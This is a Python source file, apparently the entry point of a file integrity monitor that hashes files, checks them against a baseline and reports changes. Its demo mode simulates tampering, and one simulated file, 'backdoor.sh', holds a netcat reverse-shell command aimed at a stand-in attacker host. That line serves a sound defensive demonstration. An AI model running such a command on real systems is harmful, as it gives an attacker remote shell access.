import sys
import os
import argparse
import tempfile
from datetime import datetime
from pathlib import Path

from helper import (
    BaselineManager,
    IntegrityChecker,
    ReportGenerator,
    HashCalculator,
    SensitivityRules,
    AlertSeverity,
    ChangeType
)


class FileIntegrityMonitor:
    
    def __init__(self, baseline_path: str = "fim_baseline.json"):
        self.baseline_manager = BaselineManager(baseline_path)
        self.checker = IntegrityChecker(self.baseline_manager)
    
    def create_baseline(self, paths: list, algorithm: str = "sha256",
                       exclude_patterns: list = None, verbose: bool = False) -> int:
        
        def progress(count):
            if verbose:
                print(f"  Processed {count} files...", end='\r')
        
        count = self.baseline_manager.create_baseline(
            paths, algorithm, exclude_patterns, progress
        )
        
        if verbose:
            print(f"  Processed {count} files.    ")
        
        if self.baseline_manager.save_baseline():
            return count
        return -1
    
    def check_integrity(self, exclude_patterns: list = None, 
                       verbose: bool = False) -> list:
        
        if not self.baseline_manager.load_baseline():
            raise FileNotFoundError("Baseline file not found. Create one first with --init")
        
        def progress(count):
            if verbose:
                print(f"  Checked {count} files...", end='\r')
        
        changes = self.checker.check_integrity(exclude_patterns, progress)
        
        if verbose:
            print(f"  Check complete.          ")
        
        return changes
    
    def update_baseline(self, exclude_patterns: list = None) -> int:
        if not self.baseline_manager.load_baseline():
            raise FileNotFoundError("Baseline file not found")
        
        paths = self.baseline_manager.metadata.get("monitored_paths", [])
        algorithm = self.baseline_manager.metadata.get("hash_algorithm", "sha256")
        
        return self.create_baseline(paths, algorithm, exclude_patterns)
    
    def get_baseline_info(self) -> dict:
        if not self.baseline_manager.load_baseline():
            return None
        return self.baseline_manager.metadata
    
    def generate_report(self, changes: list, format_type: str = "json") -> str:
        if format_type == "json":
            return ReportGenerator.to_json(changes)
        elif format_type == "html":
            return ReportGenerator.generate_html_report(
                changes, self.baseline_manager.metadata
            )
        return ""


def print_banner():
    print("=" * 60)
    print("  FILE INTEGRITY MONITOR")
    print("  Detect unauthorized file changes")
    print("=" * 60)


def print_changes(changes: list, limit: int = 20):
    if not changes:
        print("\n  ✅ No changes detected. All files match baseline.")
        return
    
    summary = ReportGenerator.generate_summary(changes)
    
    print("\n" + "-" * 60)
    print("  SUMMARY")
    print("-" * 60)
    print(f"  Total Changes:    {summary['total_changes']}")
    print(f"  Added:            {summary['by_type']['added']}")
    print(f"  Modified:         {summary['by_type']['modified']}")
    print(f"  Deleted:          {summary['by_type']['deleted']}")
    print(f"  Permissions:      {summary['by_type']['permission_changed']}")
    print("-" * 60)
    print(f"  Critical:         {summary['by_severity']['critical']}")
    print(f"  High:             {summary['by_severity']['high']}")
    print(f"  Medium:           {summary['by_severity']['medium']}")
    print(f"  Low:              {summary['by_severity']['low']}")
    print("-" * 60)
    
    print("\n  DETECTED CHANGES:")
    print("-" * 60)
    
    for i, change in enumerate(changes[:limit]):
        severity_icons = {
            AlertSeverity.CRITICAL: "🔴",
            AlertSeverity.HIGH: "🟠",
            AlertSeverity.MEDIUM: "🟡",
            AlertSeverity.LOW: "🔵"
        }
        
        type_icons = {
            ChangeType.ADDED: "[+]",
            ChangeType.MODIFIED: "[~]",
            ChangeType.DELETED: "[-]",
            ChangeType.PERMISSION_CHANGED: "[P]"
        }
        
        icon = severity_icons.get(change.severity, "⚪")
        type_icon = type_icons.get(change.change_type, "[?]")
        
        print(f"\n{icon} {type_icon} [{change.severity.value.upper()}] {change.change_type.value.upper()}")
        print(f"   Path: {change.path}")
        if change.details:
            print(f"   {change.details}")
        
        if change.old_record and change.new_record:
            if change.old_record.hash_value != change.new_record.hash_value:
                print(f"   Old hash: {change.old_record.hash_value[:16]}...")
                print(f"   New hash: {change.new_record.hash_value[:16]}...")
    
    if len(changes) > limit:
        print(f"\n  ... and {len(changes) - limit} more changes.")
        print("  Use --output to export full report.")


def create_demo_environment():
    demo_dir = tempfile.mkdtemp(prefix="fim_demo_")
    
    files_to_create = {
        "config.ini": "[database]\nhost=localhost\nport=5432",
        "app.py": "print('Hello World')",
        "data.txt": "Sample data file content",
        "readme.md": "# Demo Project\nThis is a test.",
        "script.sh": "#!/bin/bash\necho 'test'",
        "styles.css": "body { margin: 0; }",
        "index.html": "<html><body>Test</body></html>"
    }
    
    for filename, content in files_to_create.items():
        filepath = os.path.join(demo_dir, filename)
        with open(filepath, 'w') as f:
            f.write(content)
    
    subdir = os.path.join(demo_dir, "src")
    os.makedirs(subdir)
    with open(os.path.join(subdir, "main.py"), 'w') as f:
        f.write("def main():\n    pass")
    
    return demo_dir


def modify_demo_files(demo_dir: str):
    config_path = os.path.join(demo_dir, "config.ini")
    if os.path.exists(config_path):
        with open(config_path, 'a') as f:
            f.write("\npassword=secret123")
    
    data_path = os.path.join(demo_dir, "data.txt")
    if os.path.exists(data_path):
        os.remove(data_path)
    
    new_file = os.path.join(demo_dir, "malware.exe")
    with open(new_file, 'w') as f:
        f.write("fake malware content")
    
    new_script = os.path.join(demo_dir, "backdoor.sh")
    with open(new_script, 'w') as f:
        f.write("#!/bin/bash\nnc -e /bin/sh attacker.com 4444")


def cleanup_demo(demo_dir: str):
    import shutil
    if demo_dir and os.path.exists(demo_dir):
        shutil.rmtree(demo_dir)


def main():
    parser = argparse.ArgumentParser(
        description="File Integrity Monitor - Detect unauthorized file changes",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python main.py --init /var/www /etc/nginx
  python main.py --check
  python main.py --check --output report.json
  python main.py --check --html report.html
  python main.py --update
  python main.py --info
  python main.py --demo
        """
    )
    
    parser.add_argument("--init", nargs='+', metavar="PATH",
                       help="Initialize baseline with specified paths")
    parser.add_argument("--check", action="store_true",
                       help="Check files against baseline")
    parser.add_argument("--update", action="store_true",
                       help="Update baseline with current file states")
    parser.add_argument("--info", action="store_true",
                       help="Show baseline information")
    parser.add_argument("--demo", action="store_true",
                       help="Run demonstration with sample files")
    
    parser.add_argument("-b", "--baseline", default="fim_baseline.json",
                       help="Path to baseline file (default: fim_baseline.json)")
    parser.add_argument("-a", "--algorithm", default="sha256",
                       choices=["md5", "sha1", "sha256", "sha512"],
                       help="Hash algorithm (default: sha256)")
    parser.add_argument("-e", "--exclude", nargs='+', metavar="PATTERN",
                       help="Patterns to exclude (e.g., *.log *.tmp)")
    parser.add_argument("-o", "--output", metavar="FILE",
                       help="Output JSON report to file")
    parser.add_argument("--html", metavar="FILE",
                       help="Output HTML report to file")
    parser.add_argument("-v", "--verbose", action="store_true",
                       help="Verbose output")
    
    args = parser.parse_args()
    
    if not any([args.init, args.check, args.update, args.info, args.demo]):
        parser.print_help()
        print("\nError: Please specify an action (--init, --check, --update, --info, or --demo)")
        return 1
    
    print_banner()
    
    fim = FileIntegrityMonitor(args.baseline)
    
    if args.demo:
        print("\n[DEMO MODE]")
        print("-" * 60)
        
        demo_dir = create_demo_environment()
        demo_baseline = os.path.join(demo_dir, "demo_baseline.json")
        fim = FileIntegrityMonitor(demo_baseline)
        
        try:
            print(f"\n1. Created demo directory: {demo_dir}")
            print("   Files: config.ini, app.py, data.txt, readme.md, script.sh, styles.css, index.html")
            print("   Subdirectory: src/main.py")
            
            print("\n2. Creating baseline...")
            count = fim.create_baseline([demo_dir], args.algorithm, args.exclude, args.verbose)
            print(f"   Baseline created with {count} files")
            
            print("\n3. Simulating malicious changes...")
            print("   - Modifying config.ini (adding password)")
            print("   - Deleting data.txt")
            print("   - Adding malware.exe")
            print("   - Adding backdoor.sh")
            modify_demo_files(demo_dir)
            
            print("\n4. Running integrity check...")
            changes = fim.check_integrity(args.exclude, args.verbose)
            print_changes(changes)
            
            if args.output:
                report = fim.generate_report(changes, "json")
                with open(args.output, 'w') as f:
                    f.write(report)
                print(f"\nJSON report saved to: {args.output}")
            
            if args.html:
                report = fim.generate_report(changes, "html")
                with open(args.html, 'w') as f:
                    f.write(report)
                print(f"HTML report saved to: {args.html}")
            
        finally:
            cleanup_demo(demo_dir)
            if os.path.exists(demo_baseline):
                os.remove(demo_baseline)
            print("\n[Demo cleanup complete]")
        
        return 0
    
    if args.init:
        print(f"\nInitializing baseline...")
        print(f"  Paths: {', '.join(args.init)}")
        print(f"  Algorithm: {args.algorithm}")
        print(f"  Baseline file: {args.baseline}")
        
        valid_paths = []
        for path in args.init:
            if os.path.exists(path):
                valid_paths.append(os.path.abspath(path))
            else:
                print(f"  Warning: Path not found: {path}")
        
        if not valid_paths:
            print("Error: No valid paths specified")
            return 1
        
        count = fim.create_baseline(valid_paths, args.algorithm, args.exclude, args.verbose)
        
        if count >= 0:
            print(f"\n✅ Baseline created successfully!")
            print(f"   Files indexed: {count}")
            print(f"   Saved to: {args.baseline}")
        else:
            print("\n❌ Failed to create baseline")
            return 1
    
    elif args.check:
        print(f"\nChecking file integrity...")
        
        try:
            changes = fim.check_integrity(args.exclude, args.verbose)
        except FileNotFoundError as e:
            print(f"\n❌ Error: {e}")
            return 1
        
        print_changes(changes)
        
        if args.output:
            report = fim.generate_report(changes, "json")
            with open(args.output, 'w') as f:
                f.write(report)
            print(f"\nJSON report saved to: {args.output}")
        
        if args.html:
            report = fim.generate_report(changes, "html")
            with open(args.html, 'w') as f:
                f.write(report)
            print(f"HTML report saved to: {args.html}")
        
        summary = ReportGenerator.generate_summary(changes)
        if summary["by_severity"]["critical"] > 0:
            return 2
        elif summary["by_severity"]["high"] > 0:
            return 1
    
    elif args.update:
        print(f"\nUpdating baseline...")
        
        try:
            count = fim.update_baseline(args.exclude)
            if count >= 0:
                print(f"\n✅ Baseline updated successfully!")
                print(f"   Files indexed: {count}")
            else:
                print("\n❌ Failed to update baseline")
                return 1
        except FileNotFoundError as e:
            print(f"\n❌ Error: {e}")
            return 1
    
    elif args.info:
        info = fim.get_baseline_info()
        
        if info is None:
            print(f"\n❌ Baseline file not found: {args.baseline}")
            return 1
        
        print(f"\nBaseline Information:")
        print("-" * 40)
        print(f"  File:           {args.baseline}")
        print(f"  Created:        {info.get('created', 'N/A')}")
        print(f"  Last Updated:   {info.get('last_updated', 'N/A')}")
        print(f"  Algorithm:      {info.get('hash_algorithm', 'N/A')}")
        print(f"  Total Files:    {info.get('total_files', 0)}")
        print(f"  Monitored Paths:")
        for path in info.get('monitored_paths', []):
            print(f"    - {path}")
    
    print("\n" + "=" * 60)
    return 0


if __name__ == "__main__":
    sys.exit(main())